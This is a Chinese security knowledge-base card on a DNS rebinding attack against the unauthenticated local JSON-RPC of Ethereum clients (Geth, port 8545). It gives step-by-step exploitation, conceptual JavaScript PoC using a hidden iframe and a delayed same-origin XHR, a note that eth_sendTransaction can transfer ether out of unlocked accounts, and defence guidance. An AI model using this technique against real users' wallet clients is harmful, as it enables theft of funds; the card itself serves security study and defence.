---
id: web-generic-cors-ethereum-geth-jsonrpc-dns-rebinding-steal-eth
title: DNS 重绑定攻击以太坊客户端本地 JSON-RPC（8545）：短 TTL 域名等 60 秒缓存过期后解析到 127.0.0.1，隐藏 iframe 同源读取 eth_accounts 并经 eth_sendTransaction 转走未锁定账户的以太币
type: scenario
domain: web
path: web/generic/cors
technique: ethereum-jsonrpc-dns-rebinding-iframe-steal-eth
tags:
- dns-rebinding
- ethereum
- geth
- json-rpc
- same-origin-policy
- cors
- browser
- wallet
- localhost
- iframe
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1354
  verified_at: '2026-12-17T09:20:18+08:00'
  notes: 已对照原文全文与图片核对：以太坊客户端 localhost:8545 JSON-RPC 未鉴权、Geth 无 CORS 头仍受 DNS 重绑定、cpacia 评论原文、dnslib 自建 DNS 返回 TTL<5 但 Chrome/Firefox/Safari 缓存 60 秒、geth --rpc --testnet、Apache 80/8545 双 vhost + 隐藏 iframe 过 SOP 端口、随机子域区分多用户、等 60 秒后重解析到 127.0.0.1、假 DNS 查询优化 95%、eth_accounts 读地址余额与 eth_sendTransaction 在账户未锁定时转币、存储型 XSS 组合、已报以太坊基金会并修复，均与原文一致；图 01 显示 rebinddns.ml PoC 页面及 etherclient.ml:8545 嵌入页 alert（Found 1 ether accounts 0x22668... -> 0），与卡内描述一致。原文未给源码，PoC 已注明为概念性代码。无受影响版本/CVE；无 sources/source_url；无比赛名/题目名。dedup 复核：top 候选为 IDA Pro MCP 重绑定、通用 DNS 重绑定综述、SSRF 二次解析，均非同链，dedup_review 理由成立。
url: /docs/web/generic/cors/web-generic-cors-ethereum-geth-jsonrpc-dns-rebinding-steal-eth/
draft: false
kb_aliases:
- DNS 重绑定窃取以太坊
- Geth DNS Rebinding
- eth_sendTransaction 盗币
- 8545 JSON-RPC 重绑定
- Ethereum JSON-RPC DNS rebinding
- 浏览器 DNS 重绑定 localhost
- 短 TTL DNS 重绑定
- iframe 隐藏 DNS 重绑定
---

## 一句话结论

以太坊客户端（Geth/Mist/Parity 等）默认在 localhost:8545 提供未鉴权的 JSON-RPC，Geth 不返回任何 CORS 头看似安全，但恶意网页可用 DNS 重绑定攻破：让攻击者域名的 DNS 在浏览器缓存过期（Chrome/Firefox/Safari 均至少缓存 60 秒）后重解析到 127.0.0.1，页面就能以“同源（攻击者域名:8545）”向 127.0.0.1:8545 发 XHR 并读取响应，读账户地址/余额；账户未锁定（unlocked）时再用 eth_sendTransaction 转走以太币。

## 原理

- **本地 JSON-RPC 与 CORS**：多数以太坊客户端在 localhost 的 8545 端口运行 JSON-RPC 服务；因在 localhost，网页无法直接访问。此前电子钱包的 CORS 头问题允许网页跨域控制 localhost JSON-RPC；Geth 的 JSON-RPC 不返回任何 CORS 头，看似挡住了跨域读取，但 cpacia 评论指出「Just disabling CORS is still vulnerable to a DNS rebinding attack. It needs to be authenticated.」——Geth 的 JSON-RPC 同时未鉴权，故同样受 DNS 重绑定影响。
- **DNS 重绑定**：域名记录 TTL 可以很短（文中 DNS 服务器返回 TTL<5），但浏览器有 DNS 缓存下限：Chrome、Firefox、Safari 即使 TTL<5 也缓存 60 秒。攻击者先让域名解析到自己 IP（受害者页面/iframe 加载完），等 60 秒缓存过期后再发请求，浏览器重新解析时 DNS 服务器改答 127.0.0.1 → 请求实际发到本机 JSON-RPC；而浏览器仍认为请求属于 attacker 域名源，于是允许页面读取响应（同源策略被绕过）。
- **端口与 iframe**：同源策略（SOP）包含端口，要读 127.0.0.1:8545 的响应，页面必须在“attacker 域名:8545”源下。攻击者的 Apache 同时监听 80 和 8545 两个虚拟主机：主域 attacker.com:80 页面负责加载，隐藏 iframe 指向 random 子域:8545 执行重绑定 JS。
- **多用户隔离**：DNS 服务器按计数无法区分多个受害者，于是每次访问主域都生成一个随机子域（randomrsub.attacker.com:8545），子域名即该用户的标识，DNS 服务器按子域分别记录“首次答攻击者 IP、之后答 127.0.0.1”。
- **时序与成功率**：8545 iframe 里的 JS 先等待 60 秒（等浏览器 DNS 缓存过期）再发 XHR；作者在真正查询前加了一些“假 DNS 查询”避免时序上说错 IP，成功率优化到约 95%。
- **危害**：能读 JSON-RPC 响应即可读以太坊地址与余额；JSON-RPC 的 `eth_sendTransaction` 可从用户账户发送以太坊（账户未上锁时）。还可与存储型 XSS 组合：把资源请求指向一个 js 文件，自动插入 iframe 即可。
- **验证**：作者验证 Geth、C++ 以太坊客户端、Python 客户端均存在漏洞；PoC 在 Firefox、Chrome、Safari 上测试；已报告以太坊基金会并修复。

## 触发条件

- 受害者浏览器访问了攻击者的恶意页面（或含存储型 XSS 的页面）。
- 本机运行以太坊客户端（Geth/Mist/Parity 等），在 127.0.0.1:8545 暴露 JSON-RPC（如 `geth --rpc`），未鉴权、无 Host 头校验。
- 攻击者控制权威 DNS（可用 Python dnslib 自建），域名 TTL 短、能够按请求切换解析结果；能等到浏览器 DNS 缓存过期（60 秒）。
- 攻击者 Web 服务需在 8545 端口提供页面（用 iframe 从 80 端口主域嵌入 8545 子域页面以满足 SOP 的端口一致）。
- 要实际转币还需受害者账户未锁定（unlocked）；否则只能读取地址/余额。

## 利用步骤

1. 注册域名并把 NS 指向自建 DNS 服务器（dnslib），DNS 返回短 TTL；Apache 同时监听 80 与 8545 两个虚拟主机。
2. 受害者浏览器打开 attacker.com（80 端口）：DNS 返回攻击者真实 IP（如 87.87.87.87）。
3. 主域页面创建隐藏 iframe 指向 randomrsub.attacker.com:8545：该子域 DNS 仍答攻击者 IP（走 8545 vhost）；随机子域名作为该用户标识。
4. 8545 iframe 中的 JS 等待 60 秒（等浏览器 DNS 缓存过期）。
5. 随后 XHR 请求 randomsub.attacker.com:8545/test：浏览器重解析 DNS，这次 DNS 服务器答 127.0.0.1；请求实际到 127.0.0.1:8545，且源仍为 randomsub.attacker.com:8545 → 响应可读。
6. 调用 JSON-RPC（eth_accounts 等）读账户地址与余额（PoC 的 alert 显示 `Found 1 ether accounts 0x2266... -> 0`）。
7. 账户未锁定时调用 eth_sendTransaction 向攻击者地址转币。
8. 在正式 DNS 查询前插入若干假查询优化时序，可使成功率约 95%。

## PoC

```text
# 启动本地 JSON-RPC（文章在测试网验证）
geth --rpc --testnet
```

```javascript
// 概念性代码（原文 PoC：min.js / main.js / server.py，放在 rebinddns.ml）
// 1) 主域 80 端口页面：为每个访问者生成随机子域 iframe（端口 8545）
const sub = Math.random().toString(36).slice(2);
const f = document.createElement('iframe');
f.src = `http://${sub}.attacker.com:8545/`;
f.style.display = 'none';
document.body.appendChild(f);

// 2) 8545 页面（main.js）：等 60 秒让浏览器 DNS 缓存过期，再同源 XHR 到 127.0.0.1:8545
setTimeout(() => {
  const xhr = new XMLHttpRequest();
  xhr.open('POST', '/');   // 同源：<sub>.attacker.com:8545
  xhr.setRequestHeader('Content-Type', 'application/json');
  xhr.onload = () => alert(xhr.responseText);
  xhr.send(JSON.stringify({jsonrpc: "2.0", method: "eth_accounts", params: [], id: 1}));
}, 60000);
```

```python
# server.py（DNS 服务器，dnslib）：按子域计数/计时，先答攻击者 IP，缓存过期后答 127.0.0.1；TTL < 5
# 具体实现原文只给出文件清单与描述，此处为概念说明
```

说明：原文未展示完整源码（在其 GitHub），以上为按文章描述整理的概念性代码。PoC 站点打开后页面显示 "This is the PoC of Geth DNS Rebinding"，等待 9 秒时弹窗来自 `w17dejx8iiks53xr.etherclient.ml:8545` 的嵌入页：`Found 1 ether accounts 0x22668da781f01fd537a7cba7eff4e6fcdcc79 -> 0`。

## 变体与关联

- 同手法（DNS 重绑定打 localhost 本地服务）见 [[web-generic-cors-mlflow-dns-rebinding-missing-host-validation]]（缺 Host/Origin 校验的本地 REST API）与 [[web-generic-cors-vmware-fusion-amsrv-local-api-info-leak]]（本地 API 无鉴权 + 恶意网页 XHR）；本地服务跨域还会见 [[web-generic-cors-ollama-desktop-origin-wildcard-csrf]]。
- 可结合存储型 XSS：在站点响应里插 iframe 或加载一个 js 文件，即可对访问者本机的钱包发起重绑定（文章原文）。
- 适配其它本地 JSON-RPC 服务：任何监听 localhost、无鉴权、不校验 Host 头的服务（其它钱包/节点/管理 API）都可套同一 DNS 重绑定框架；端口不是 8545 时 iframe 的源端口随之调整。

## 检测与防御

- 客户端侧：JSON-RPC 必须鉴权（文章引用 cpacia 评论：needs to be authenticated）；校验 Host 头，只接受 localhost/127.0.0.1；只绑定 127.0.0.1；钱包账户不要长期 unlocked。
- 用户侧：钱包客户端运行时不要访问不可信页面；及时升级客户端（该问题已报告以太坊基金会并修复）。
- 检测：DNS 日志中同一域名短时间内解析结果由公网 IP 变为 127.0.0.1；JSON-RPC 访问日志里 Host 为外部域名的请求；浏览器对 localhost 的跨源请求告警。
- 缓解：浏览器私有网络访问（PNA）等策略限制公网页面访问本地地址；DNS pinning 类防护。
